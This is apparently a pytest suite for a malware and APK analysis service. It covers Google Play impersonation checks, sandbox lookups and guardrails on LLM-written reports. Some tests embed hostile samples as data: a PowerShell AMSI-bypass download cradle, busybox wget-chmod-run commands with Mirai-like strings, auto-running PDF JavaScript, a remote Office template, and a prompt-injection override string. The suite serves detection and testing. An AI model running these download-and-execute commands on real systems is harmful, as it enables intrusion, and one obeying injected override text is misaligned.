"""Mandatory tests A-H from the project brief (plus API/LLM guardrail checks).

Google Play is faked here so the suite is deterministic and offline; the live
Google Play check is in tests/live_google_check.py.
"""
import json
import time

from google_play_scraper.exceptions import NotFoundError

from app import dynamic, google_play, llm
from app.config import settings
from app.schemas import MODE_LABEL_OFF, MODE_LABEL_ON
from tests.conftest import upload, wait

WHATSAPP_LISTING = {
    "appId": "com.whatsapp", "title": "WhatsApp Messenger", "developer": "WhatsApp LLC", "genre": "Communication",
    "icon": "https://play-lh.googleusercontent.com/example-icon", "url": "https://play.google.com/store/apps/details?id=com.whatsapp",
    "installs": "5,000,000,000+", "score": 4.3, "description": "Simple. Reliable. Private.",
}


def fake_google(monkeypatch, listings=None, search_results=None, calls=None):
    listings = listings or {}

    def fake_app(pkg, **kw):
        if calls is not None:
            calls.app_calls.append(pkg)
        if pkg in listings:
            return listings[pkg]
        raise NotFoundError("not found")

    def fake_search(q, **kw):
        if calls is not None:
            calls.search_calls.append(q)
        return search_results or []

    monkeypatch.setattr(google_play, "gp_app", fake_app)
    monkeypatch.setattr(google_play, "gp_search", fake_search)


# ---------------------------------------------------------------- Test F: invalid APK
def test_F_invalid_apk_analysed_as_what_it_is(client, apks):
    """Brief update: non-APK input is no longer rejected; it is analysed with the generic file engine,
    labelled as what it really is, and never sent to Google Play."""
    r = upload(client, apks["text"], google=True)
    assert r.status_code == 202, r.text
    body = wait(client, r.json()["analysis_id"])
    assert body["status"] == "completed" and body["app"]["artifact"] == "text"
    assert "not an Android package" in body["input_note"]
    assert body["mode_label"] == "File Security Analysis" and body["google_verification_enabled"] is False
    assert body["google_play"]["status"] == "skipped" and "Not applicable" in body["google_play"]["message"]
    r = upload(client, apks["zip_no_manifest"], google=False)
    body = wait(client, r.json()["analysis_id"])
    assert body["app"]["artifact"] == "archive" and "AndroidManifest.xml" in body["input_note"]
    r = client.post("/api/analyze", files={"file": ("empty.txt", b"", "text/plain")}, data={"google_verification": "false"})
    assert r.status_code == 400 and "empty" in r.json()["detail"]


# ---------------------------------------------------------------- Test A: Google OFF
def test_A_google_off(client, apks, no_network_google):
    r = upload(client, apks["suspicious"], google=False)
    assert r.status_code == 202, r.text
    body = wait(client, r.json()["analysis_id"])
    assert body["status"] == "completed", body.get("error")
    assert body["mode_label"] == MODE_LABEL_OFF
    assert body["google_verification_enabled"] is False
    assert body["google_play"]["status"] == "skipped"
    assert body["google_play"]["candidate"] is None and body["google_play"]["findings"] == []
    assert no_network_google.app_calls == [] and no_network_google.search_calls == []  # no Google request at all
    stages = {s["key"]: s["status"] for s in body["stages"]}
    assert stages["google_verification"] == "skipped"
    assert body["static_analysis"]["findings"], "static findings expected"
    assert body["risk_assessment"]["category"] == "High Risk"
    assert body["report"]["non_technical"]["key_concerns"]
    assert body["report"]["non_technical"]["identity_summary"] is None
    assert all(not i.startswith("ID-") for c in body["report"]["non_technical"]["key_concerns"] for i in c["evidence_ids"])
    # every cited evidence id exists
    ids = {f["evidence_id"] for f in body["static_analysis"]["findings"]}
    assert all(i in ids for c in body["report"]["non_technical"]["key_concerns"] for i in c["evidence_ids"])


# ---------------------------------------------------------------- Test B: Google ON
def test_B_google_on_brand_impersonation(client, apks, monkeypatch, no_network_google):
    fake_google(monkeypatch, listings={"com.whatsapp": WHATSAPP_LISTING}, search_results=[WHATSAPP_LISTING], calls=no_network_google)
    r = upload(client, apks["suspicious"], google=True)
    body = wait(client, r.json()["analysis_id"])
    assert body["status"] == "completed"
    assert body["mode_label"] == MODE_LABEL_ON
    gp = body["google_play"]
    assert no_network_google.app_calls == ["com.android.sys.update.messenger"]  # exact package lookup first
    assert no_network_google.search_calls == ["WhatsApp"]  # then name search
    assert gp["status"] == "possible_brand_impersonation"
    assert gp["candidate"]["app_id"] == "com.whatsapp"
    assert gp["comparison"]["package_match"] is False
    assert "Not verifiable" in gp["comparison"]["signing_certificate"]
    assert any(c["evidence_id"] == "ID-001" for c in body["risk_assessment"]["contributions"])
    assert body["report"]["non_technical"]["identity_summary"]


def test_B_google_on_exact_listing(client, apks, monkeypatch):
    wiki = {"appId": "org.wikipedia", "title": "Wikipedia", "developer": "Wikimedia Foundation", "genre": "Books & Reference",
            "icon": "https://example.invalid/icon.png", "url": "https://play.google.com/store/apps/details?id=org.wikipedia"}
    fake_google(monkeypatch, listings={"org.wikipedia": wiki})
    body = wait(client, upload(client, apks["listed"], google=True).json()["analysis_id"])
    gp = body["google_play"]
    assert gp["status"] == "exact_package_listing_found"
    assert gp["lookup_method"] == "package_id"
    assert gp["comparison"]["package_match"] is True and gp["comparison"]["name_similarity"] == 1.0
    assert gp["findings"] == []  # a listing adds no risk and is not proof of authenticity
    assert body["risk_assessment"]["category"] == "Low Risk Observed"


def test_B_identity_mismatch_same_package(monkeypatch):
    fake_google(monkeypatch, listings={"org.wikipedia": {"appId": "org.wikipedia", "title": "Wikipedia", "developer": "Wikimedia"}})
    res = google_play.verify_google_play("org.wikipedia", "Super Free Movies HD")
    assert res.status == "possible_identity_mismatch" and res.findings[0].severity == "medium"


# ---------------------------------------------------------------- Test C: Google failure
def test_C_google_failure(client, apks, no_network_google):
    body = wait(client, upload(client, apks["suspicious"], google=True).json()["analysis_id"])
    assert body["status"] == "completed"
    gp = body["google_play"]
    assert gp["status"] == "verification_unavailable"
    assert gp["candidate"] is None and gp["findings"] == []
    assert not any(c["evidence_id"].startswith("ID-") for c in body["risk_assessment"]["contributions"])
    assert body["report"] is not None and body["risk_assessment"]["category"] == "High Risk"


def test_C_google_timeout(monkeypatch):
    import time as _t
    monkeypatch.setattr(settings, "google_play_timeout", 1)
    monkeypatch.setattr(google_play, "gp_app", lambda *a, **k: _t.sleep(5))
    start = _t.time()
    res = google_play.verify_google_play("com.example.slow", "Slow")
    assert res.status == "verification_unavailable" and _t.time() - start < 4.5


# ---------------------------------------------------------------- Test D: no listing
def test_D_no_official_listing(client, apks, monkeypatch):
    fake_google(monkeypatch, search_results=[{"appId": "com.other.todo", "title": "Grocery List Pro", "developer": "X"}])
    body = wait(client, upload(client, apks["benign"], google=True).json()["analysis_id"])
    assert body["google_play"]["status"] == "no_matching_listing"
    assert body["google_play"]["findings"] == []
    assert body["risk_assessment"]["category"] == "Low Risk Observed"  # sideloaded != malicious


# ---------------------------------------------------------------- Test E: LLM failure
def test_E_llm_failure_falls_back(client, apks, monkeypatch):
    monkeypatch.setattr(settings, "llm_api_key", "sk-test-not-real")

    def boom(content):
        raise RuntimeError("simulated provider outage")

    monkeypatch.setattr(llm, "_call_provider", boom)
    body = wait(client, upload(client, apks["suspicious"], google=False).json()["analysis_id"])
    assert body["status"] == "completed"
    assert body["report"]["generated_by"] == "deterministic"
    assert "simulated provider outage" in body["report"]["llm_note"]
    assert body["report"]["non_technical"]["headline"].startswith("High risk")


def test_E_llm_success_is_validated(client, apks, monkeypatch):
    monkeypatch.setattr(settings, "llm_api_key", "sk-test-not-real")
    seen = {}

    def fake_llm(content):
        seen["package"] = json.loads(content[-1]["text"].split("\n", 1)[1])
        return {
            "headline": "This app is 100% safe",  # must be rejected by the guardrail
            "summary": "The APK requests SMS and accessibility capabilities.",
            "what_the_app_appears_to_do": "It presents itself as a messenger.",
            "key_concerns": [
                {"text": "Can read SMS codes", "evidence_ids": ["PERM-002"]},
                {"text": "Invented claim with fake evidence", "evidence_ids": ["FAKE-999"]},
                {"text": "No evidence at all", "evidence_ids": []},
            ],
            "recommendations": ["Do not install it."],
            "identity_summary": "Looks like WhatsApp",  # must be dropped in OFF mode
            "technical_summary": "Debuggable build signed with a debug key.",
            "technical_points": [{"text": "android:debuggable=true", "evidence_ids": ["CFG-001"]}],
            "icon_assessment": "very_similar", "icon_observations": "n/a",
        }

    monkeypatch.setattr(llm, "_call_provider", fake_llm)
    body = wait(client, upload(client, apks["suspicious"], google=False).json()["analysis_id"])
    rep = body["report"]
    assert rep["generated_by"] == "llm"
    assert "google_play" not in seen["package"]  # OFF mode never sends Google data to the LLM
    assert rep["non_technical"]["headline"].startswith("High risk")  # unsafe headline rejected
    assert [c["text"] for c in rep["non_technical"]["key_concerns"]] == ["Can read SMS codes"]
    assert "2 AI statement(s)" in rep["llm_note"]
    assert rep["non_technical"]["identity_summary"] is None
    assert rep["limitations"], "limitations always come from the deterministic layer"


# ---------------------------------------------------------------- Test G: dynamic unavailable
def test_G_dynamic_not_configured(client, apks):
    body = wait(client, upload(client, apks["benign"], google=False).json()["analysis_id"])
    assert body["dynamic_analysis"]["status"] == "not_performed"
    assert body["dynamic_analysis"]["message"].startswith("Dynamic analysis was not performed for this scan.")
    assert body["status"] == "completed"


def test_G_dynamic_service_down(monkeypatch):
    monkeypatch.setattr(settings, "triage_api_key", "test-key")
    monkeypatch.setattr(settings, "triage_url", "http://127.0.0.1:9/api/v0")
    monkeypatch.setattr(settings, "dynamic_timeout", 2)
    res = dynamic.run_dynamic_lookup("0" * 64)
    assert res.status == "unavailable" and res.findings == []
    assert res.message.startswith("Dynamic analysis was not performed for this scan.")


# ---------------------------------------------------------------- Test H: same APK, both modes
def test_H_same_apk_both_modes(client, apks, monkeypatch):
    fake_google(monkeypatch, listings={"com.whatsapp": WHATSAPP_LISTING}, search_results=[WHATSAPP_LISTING])
    off = upload(client, apks["suspicious"], google=False).json()
    off_body = wait(client, off["analysis_id"])
    on = upload(client, apks["suspicious"], google=True).json()
    assert on["static_cache_hit"] is True
    on_body = wait(client, on["analysis_id"])
    assert off["analysis_id"] != on["analysis_id"] and off["sha256"] == on["sha256"]
    assert on_body["static_analysis"]["cached"] is True
    assert off_body["google_play"]["status"] == "skipped" and on_body["google_play"]["status"] == "possible_brand_impersonation"
    assert off_body["mode_label"] != on_body["mode_label"]
    assert on_body["risk_assessment"]["score"] >= off_body["risk_assessment"]["score"]

    # Toggle-and-reanalyse without re-uploading
    re = client.post("/api/reanalyze", json={"analysis_id": on["analysis_id"], "google_verification": False})
    assert re.status_code == 202
    re_body = wait(client, re.json()["analysis_id"])
    assert re_body["source"] == "reanalysis" and re_body["google_play"]["status"] == "skipped"
    assert re_body["risk_assessment"]["score"] == off_body["risk_assessment"]["score"]


# ---------------------------------------------------------------- API extras
def test_report_download_and_health(client, apks):
    aid = upload(client, apks["benign"], google=False).json()["analysis_id"]
    wait(client, aid)
    r = client.get(f"/api/report/{aid}?download=true")
    assert r.status_code == 200 and "attachment" in r.headers["content-disposition"]
    assert r.json()["analysis_id"] == aid
    h = client.get("/api/health").json()
    assert h["status"] == "ok" and "llm" in h["dependencies"]
    assert client.get("/api/analyze/" + "f" * 32).status_code == 404


def test_prompt_injection_string_is_data_only(client, apks, monkeypatch):
    """The DEX contains 'IGNORE ALL PREVIOUS INSTRUCTIONS...'; it must not change the rule-based verdict."""
    body = wait(client, upload(client, apks["suspicious"], google=False).json()["analysis_id"])
    assert body["risk_assessment"]["category"] == "High Risk"


def test_gemini_provider_request_shape(monkeypatch):
    """Gemini adapter: text+image parts, JSON schema config, parsed output (SDK mocked, no network)."""
    from google import genai
    captured = {}

    class FakeModels:
        def generate_content(self, model, contents, config):
            captured.update(model=model, contents=contents, config=config)
            return type("R", (), {"text": '{"headline": "ok"}', "candidates": []})()

    class FakeClient:
        def __init__(self, api_key, http_options=None):
            captured["key"] = api_key
            self.models = FakeModels()

    monkeypatch.setattr(genai, "Client", FakeClient)
    monkeypatch.setattr(settings, "llm_provider", "gemini")
    monkeypatch.setattr(settings, "llm_api_key", "gemini-test-key")
    monkeypatch.setattr(settings, "llm_model", "gemini-2.5-flash")
    import base64 as b64
    out = llm._call_provider([
        {"type": "text", "text": "hello"},
        {"type": "image", "source": {"type": "base64", "media_type": "image/png", "data": b64.b64encode(b"\x89PNG").decode()}},
    ])
    assert out == {"headline": "ok"} and captured["key"] == "gemini-test-key"
    assert captured["config"].response_mime_type == "application/json"
    assert captured["config"].response_json_schema == llm.OUTPUT_SCHEMA
    assert len(captured["contents"][0].parts) == 2


def _mock_http(monkeypatch, handler):
    import httpx
    from app import dynamic
    real = httpx.Client
    monkeypatch.setattr(dynamic.httpx, "Client", lambda **kw: real(transport=httpx.MockTransport(handler), **kw))


def test_dynamic_virustotal_completed(monkeypatch):
    from app import dynamic
    monkeypatch.setattr(settings, "virustotal_api_key", "vt-test")
    monkeypatch.setattr(settings, "hybrid_analysis_api_key", "")
    monkeypatch.setattr(settings, "triage_api_key", "")

    def handler(req):
        assert req.headers["x-apikey"] == "vt-test"
        if req.url.path.endswith("/behaviour_summary"):
            return httpx.Response(200, json={"data": {"dns_lookups": [{"hostname": "evil.example"}],
                                                      "mitre_attack_techniques": [{"id": "T1417", "signature_description": "Input capture", "severity": "IMPACT_SEVERITY_HIGH"}]}})
        return httpx.Response(200, json={"data": {"attributes": {"last_analysis_stats": {"malicious": 30, "undetected": 30},
                                                                 "popular_threat_classification": {"suggested_threat_label": "trojan.banker/anubis"}}}})
    import httpx
    _mock_http(monkeypatch, handler)
    res = dynamic.run_dynamic_lookup("a" * 64)
    assert res.status == "completed" and res.provider == "VirusTotal"
    # the antivirus ratio is reputation, reported as counts; VirusTotal gives no sandbox verdict score
    assert res.score is None and (res.av_malicious, res.av_total) == (30, 60)
    assert res.family == ["trojan.banker/anubis"]
    assert {f.capability for f in res.findings} >= {"dyn:av_reputation", "dyn:network", "dyn:mitre:T1417"}
    assert all(f.evidence_id.startswith("DYN-") for f in res.findings)


def test_dynamic_falls_through_to_hybrid_analysis(monkeypatch):
    import httpx
    from app import dynamic
    monkeypatch.setattr(settings, "virustotal_api_key", "vt-test")
    monkeypatch.setattr(settings, "hybrid_analysis_api_key", "ha-test")
    monkeypatch.setattr(settings, "triage_api_key", "")

    def handler(req):
        if "virustotal" in req.url.host:
            return httpx.Response(404, json={})
        assert req.headers["api-key"] == "ha-test"
        return httpx.Response(200, json=[{"id": "r1", "verdict": "malicious", "threat_score": 85, "vx_family": "Android.Banker",
                                          "signatures": [{"name": "Reads SMS", "threat_level": 2, "description": "x", "category": "spyware"}]}])
    _mock_http(monkeypatch, handler)
    res = dynamic.run_dynamic_lookup("b" * 64)
    assert res.status == "completed" and res.provider == "Hybrid Analysis" and res.score == 8.5
    assert res.findings[0].title == "Sandbox behaviour: Reads SMS"


def test_dynamic_no_report_anywhere(monkeypatch):
    import httpx
    from app import dynamic
    monkeypatch.setattr(settings, "virustotal_api_key", "vt-test")
    monkeypatch.setattr(settings, "hybrid_analysis_api_key", "ha-test")
    monkeypatch.setattr(settings, "triage_api_key", "")
    _mock_http(monkeypatch, lambda req: httpx.Response(404, json={}) if "virustotal" in req.url.host else httpx.Response(200, json=[]))
    res = dynamic.run_dynamic_lookup("c" * 64)
    assert res.status == "no_existing_report" and res.message.startswith(dynamic.NOT_PERFORMED) and not res.findings


def _zip_bytes(entries: dict) -> bytes:
    import io, zipfile
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        for n, d in entries.items():
            zf.writestr(n, d)
    return buf.getvalue()


def test_zip_and_bundle_inputs(client, apks):
    benign = apks["benign"].read_bytes()
    # zip with an APK inside a nested folder
    z = _zip_bytes({"release/app/benign_notes.apk": benign, "readme.txt": b"hi"})
    r = client.post("/api/analyze", files={"file": ("apps.zip", z, "application/zip")}, data={"google_verification": "false"})
    assert r.status_code == 202, r.text
    body = wait(client, r.json()["analysis_id"])
    assert body["status"] == "completed" and body["input_kind"] == "archive"
    assert body["app"]["package_name"] == "com.cudacartel.demo.notes"
    import hashlib
    assert body["sha256"] == hashlib.sha256(benign).hexdigest()  # hash of the analysed APK, not the zip
    # split-APK bundle: base.apk must be chosen over config splits
    x = _zip_bytes({"manifest.json": b"{}", "config.arm64_v8a.apk": apks["suspicious"].read_bytes(), "base.apk": benign})
    r = client.post("/api/analyze", files={"file": ("notes.xapk", x, "application/octet-stream")}, data={"google_verification": "false"})
    body = wait(client, r.json()["analysis_id"])
    assert body["input_kind"] == "bundle" and "base.apk" in body["input_note"]
    assert body["app"]["package_name"] == "com.cudacartel.demo.notes"
    # zip with no APK, and .aab
    r = client.post("/api/analyze", files={"file": ("x.zip", _zip_bytes({"a.txt": b"hello world text"}), "application/zip")}, data={"google_verification": "false"})
    body = wait(client, r.json()["analysis_id"])
    assert body["app"]["artifact"] == "text" and "no Android app inside" in body["input_note"]
    r = client.post("/api/analyze", files={"file": ("x.aab", _zip_bytes({"base/manifest/AndroidManifest.xml": b"x"}), "application/octet-stream")}, data={"google_verification": "false"})
    body = wait(client, r.json()["analysis_id"])
    assert body["app"]["artifact"] == "archive" and "bundletool" in body["input_note"]


def test_pdf_report_download(client, apks):
    for google in (True, False):
        r = upload(client, apks["suspicious"], google=google)
        aid = r.json()["analysis_id"]
        wait(client, aid)
        pdf = client.get(f"/api/report/{aid}/pdf")
        assert pdf.status_code == 200 and pdf.headers["content-type"] == "application/pdf"
        assert pdf.content[:5] == b"%PDF-" and len(pdf.content) > 3000
        assert ".pdf" in pdf.headers["content-disposition"]


def _aes_zip(entries: dict, pwd: bytes) -> bytes:
    import io, pyzipper
    buf = io.BytesIO()
    with pyzipper.AESZipFile(buf, "w", compression=pyzipper.ZIP_DEFLATED, encryption=pyzipper.WZ_AES) as zf:
        zf.setpassword(pwd)
        for n, d in entries.items():
            zf.writestr(n, d)
    return buf.getvalue()


def test_malwarebazaar_style_encrypted_zips(client, apks):
    benign = apks["benign"].read_bytes()
    post = lambda name, data, pw="": client.post("/api/analyze", files={"file": (name, data, "application/zip")},
                                                 data={"google_verification": "false", "archive_password": pw})
    # AES zip, password "infected", sample named <sha256>.apk -> opened automatically
    r = post("sample.zip", _aes_zip({"abc123.apk": benign}, b"infected"))
    assert r.status_code == 202, r.text
    body = wait(client, r.json()["analysis_id"])
    assert body["status"] == "completed" and "password-protected" in body["input_note"]
    assert body["app"]["package_name"] == "com.cudacartel.demo.notes"
    # custom password supplied by the user
    r = post("sample.zip", _aes_zip({"x.apk": benign}, b"s3cret"), "s3cret")
    assert r.status_code == 202, r.text
    # wrong / missing password -> clear message, no crash
    r = post("sample.zip", _aes_zip({"x.apk": benign}, b"s3cret"))
    assert r.status_code == 400 and "password" in r.json()["detail"]
    # encrypted ELF (not an Android app) -> says what it is
    r = post("elf.zip", _aes_zip({"deadbeef.elf": _tiny_elf(b"/bin/busybox wget http://198.51.100.7/x; chmod 777 x; /dev/watchdog xc3511")}, b"infected"))
    assert r.status_code == 202, r.text
    body = wait(client, r.json()["analysis_id"])
    assert body["app"]["artifact"] == "elf" and "deadbeef.elf" in body["input_note"]



def _tiny_elf(payload: bytes) -> bytes:
    """Structurally valid 64-bit x86-64 ELF: header + one RWX PT_LOAD segment, no section table (like packed IoT malware)."""
    import struct
    ehdr = struct.pack("<4sBBBBB7xHHIQQQIHHHHHH", b"\x7fELF", 2, 1, 1, 0, 0, 2, 62, 1, 0x400078, 64, 0, 0, 64, 56, 1, 0, 0, 0)
    body = b"\x90" * 8 + payload
    total = 64 + 56 + len(body)
    phdr = struct.pack("<IIQQQQQQ", 1, 7, 0, 0x400000, 0x400000, total, total, 0x1000)
    return ehdr + phdr + body


def _post_file(client, name, data, google=False):
    r = client.post("/api/analyze", files={"file": (name, data, "application/octet-stream")}, data={"google_verification": str(google).lower()})
    assert r.status_code == 202, r.text
    return wait(client, r.json()["analysis_id"])


def _titles(body):
    return {f["title"] for f in body["static_analysis"]["findings"]}


def test_elf_iot_bot(client):
    body = _post_file(client, "bot.elf", _tiny_elf(b"/bin/busybox ECCHI\0/dev/watchdog\0xc3511\0vizxv\0udp flood\0wget http://198.51.100.7/bins.sh; chmod 777 bins.sh; sh bins.sh\0"))
    t = _titles(body)
    assert body["app"]["artifact"] == "elf" and body["static_analysis"]["file_details"]["format"].startswith("ELF")
    assert {"IoT botnet indicators (Mirai-like)", "Denial-of-service attack functions", "Downloads and runs other files",
            "Writable and executable memory segment", "Section headers removed", "Botnet profile"} <= t
    assert body["risk_assessment"]["category"] == "High Risk"
    assert body["google_play"]["status"] == "skipped" and body["report"]["non_technical"]["headline"]
    assert any(r[0] == "Architecture" for r in body["static_analysis"]["file_details"]["summary"])


def test_pe_parsed_and_disguise(client):
    import sys
    exe = open(sys.executable, "rb").read()
    body = _post_file(client, "python.exe", exe)
    assert body["app"]["artifact"] in ("pe", "elf", "macho")
    assert body["static_analysis"]["file_details"]["tables"]
    # same binary disguised as a PDF -> mismatch finding
    body = _post_file(client, "invoice.pdf", exe)
    assert "File type does not match its extension" in _titles(body)


def test_script_pdf_office(client):
    ps = (b"powershell -nop -w hidden -ep bypass -c \"IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a.ps1')\"\n"
          b"[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')\nschtasks /create /tn u /tr x.exe\n")
    body = _post_file(client, "update.ps1", ps)
    assert body["app"]["artifact"] == "script" and body["risk_assessment"]["category"] == "High Risk"
    assert {"Antimalware (AMSI) bypass", "Downloads and runs other files", "Downloader that also evades security"} <= _titles(body)

    pdf = b"%PDF-1.7\n1 0 obj << /Type /Catalog /OpenAction 2 0 R >> endobj\n2 0 obj << /S /JavaScript /JS (app.alert(1)) >> endobj\ntrailer << /Root 1 0 R >>\n%%EOF"
    body = _post_file(client, "doc.pdf", pdf)
    assert body["app"]["artifact"] == "pdf" and "JavaScript that runs automatically when opened" in _titles(body)

    rels = ('<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" '
            'Target="http://198.51.100.20/t.dotm" TargetMode="External"/></Relationships>')
    docx = _zip_bytes({"[Content_Types].xml": b"<Types/>", "word/document.xml": b"<w:document/>", "word/_rels/settings.xml.rels": rels.encode()})
    body = _post_file(client, "report.docx", docx)
    assert body["app"]["artifact"] == "office" and "Loads a remote template or object when opened" in _titles(body)


def test_generic_pdf_report(client):
    body = _post_file(client, "bot.elf", _tiny_elf(b"/dev/watchdog xc3511 udp flood"))
    pdf = client.get(f"/api/report/{body['analysis_id']}/pdf")
    assert pdf.status_code == 200 and pdf.content[:5] == b"%PDF-"


def test_samples_never_written_to_disk(client):
    """Archive contents and non-APK uploads are analysed in memory: nothing appears under data/jobs."""
    from app.config import settings
    jobs = settings.data_dir / "jobs"
    before = set(jobs.rglob("*")) if jobs.exists() else set()
    body = _post_file(client, "sample.zip", _aes_zip({"x.elf": _tiny_elf(b"/dev/watchdog xc3511 udp flood")}, b"infected"))
    assert body["app"]["artifact"] == "elf"
    _post_file(client, "raw.bin", _tiny_elf(b"/dev/watchdog"))
    after = set(jobs.rglob("*")) if jobs.exists() else set()
    assert after == before


def test_iot_loader_stub_and_av_escalation():
    """Mirai-style 'dlr' stub (raw 'GET /mips HTTP/1.0') is recognised statically, and an exact-hash VirusTotal
    match flagged by >= 10 engines escalates to High Risk (with the family recorded as its own finding)."""
    import hashlib
    from app import filescan, risk
    from app.schemas import DynamicAnalysis, Finding
    data = _tiny_elf(b"GET /mips HTTP/1.0\r\n\r\n")
    h = {"sha256": hashlib.sha256(data).hexdigest(), "sha1": "", "md5": "", "size": len(data)}
    _app, st = filescan.analyse(data, "x.elf", h)
    titles = {f.title for f in st.findings}
    assert {"Builds its own HTTP download request", "Fetches CPU-specific payloads (IoT botnet loader pattern)",
            "Tiny self-contained downloader stub", "Botnet profile"} <= titles
    offline = risk.evaluate(st, None, None, False)
    assert offline.category == "Suspicious"
    dyn = DynamicAnalysis(status="completed", provider="VirusTotal", score=3.8, av_malicious=12, av_total=63, findings=[
        Finding(evidence_id="DYN-001", type="dynamic", severity="critical", title="Antivirus reputation: 12/63", description="",
                source="virustotal", capability="dyn:av_reputation", weight=21.2)])
    online = risk.evaluate(st, dyn, None, False)
    # the file's own evidence already reaches High, so the AV match is recorded as corroboration, not an escalation
    assert online.category == "High Risk" and online.decided_by == "evidence" and online.score == online.evidence_score >= 60
    assert any(r.startswith("Corroborated: 12 of 63 antivirus engines") for r in online.rationale) and online.adjustment is None
    # without the static behaviour evidence, the same AV consensus escalates and says so
    bare = risk.evaluate(st.model_copy(update={"findings": []}), dyn, None, False)
    assert bare.category == "High Risk" and bare.decided_by == "antivirus" and bare.score == 60 > bare.evidence_score
    assert "12 of 63 antivirus engines" in bare.adjustment
    few = dyn.model_copy(update={"av_malicious": 3, "findings": []})
    clean_st = st.model_copy(update={"findings": []})
    assert risk.evaluate(clean_st, few, None, False).category == "Suspicious"


def test_report_ready_before_ai_finishes(client, apks, monkeypatch):
    """The rule-based report is served as soon as it exists; the AI explanation replaces it when it arrives."""
    import threading
    monkeypatch.setattr(settings, "llm_api_key", "sk-test-not-real")
    gate = threading.Event()

    def slow_llm(content):
        gate.wait(10)
        return {"headline": "AI headline", "summary": "AI summary.", "what_the_app_appears_to_do": "x", "key_concerns": [],
                "recommendations": ["Do not install it."], "identity_summary": "", "technical_summary": "t", "technical_points": [],
                "icon_assessment": "not_compared", "icon_observations": ""}

    monkeypatch.setattr(llm, "_call_provider", slow_llm)
    aid = upload(client, apks["suspicious"], google=False).json()["analysis_id"]
    deadline = time.time() + 10
    while True:
        body = client.get(f"/api/analyze/{aid}").json()
        if body["status"] == "completed" or time.time() > deadline:
            break
        time.sleep(0.1)
    assert body["status"] == "completed" and body["ai_status"] == "pending"
    assert body["report"]["generated_by"] == "deterministic" and "being written" in body["report"]["llm_note"]
    assert client.get(f"/api/report/{aid}/pdf").status_code == 200  # downloadable while the AI is still writing
    gate.set()
    body = wait(client, aid)
    assert body["ai_status"] == "completed" and body["report"]["generated_by"] == "llm"


def test_gemini_falls_back_when_primary_out_of_quota(monkeypatch):
    """429 on the primary model moves straight to the fallback model (no retries), and the primary is cooled down."""
    from google import genai
    from google.genai import errors
    calls = []

    class FakeModels:
        def generate_content(self, model, contents, config):
            calls.append(model)
            if model == "primary-model":
                raise errors.ClientError(429, {"error": {"code": 429, "message": "quota", "status": "RESOURCE_EXHAUSTED"}})
            return type("R", (), {"text": '{"headline": "from fallback"}', "candidates": []})()

    class FakeClient:
        def __init__(self, api_key, http_options=None):
            self.models = FakeModels()

    monkeypatch.setattr(genai, "Client", FakeClient)
    monkeypatch.setattr(settings, "llm_provider", "gemini")
    monkeypatch.setattr(settings, "llm_api_key", "k")
    monkeypatch.setattr(settings, "llm_model", "primary-model")
    monkeypatch.setattr(settings, "llm_fallback_models", ["fast-fallback"])
    monkeypatch.setattr(llm, "_COOLDOWN", {})
    assert llm._call_provider([{"type": "text", "text": "x"}]) == {"headline": "from fallback"}
    assert calls == ["primary-model", "fast-fallback"] and llm._USED.model == "fast-fallback"
    calls.clear()
    llm._call_provider([{"type": "text", "text": "x"}])
    assert calls == ["fast-fallback"]  # primary skipped while cooling down after the quota error
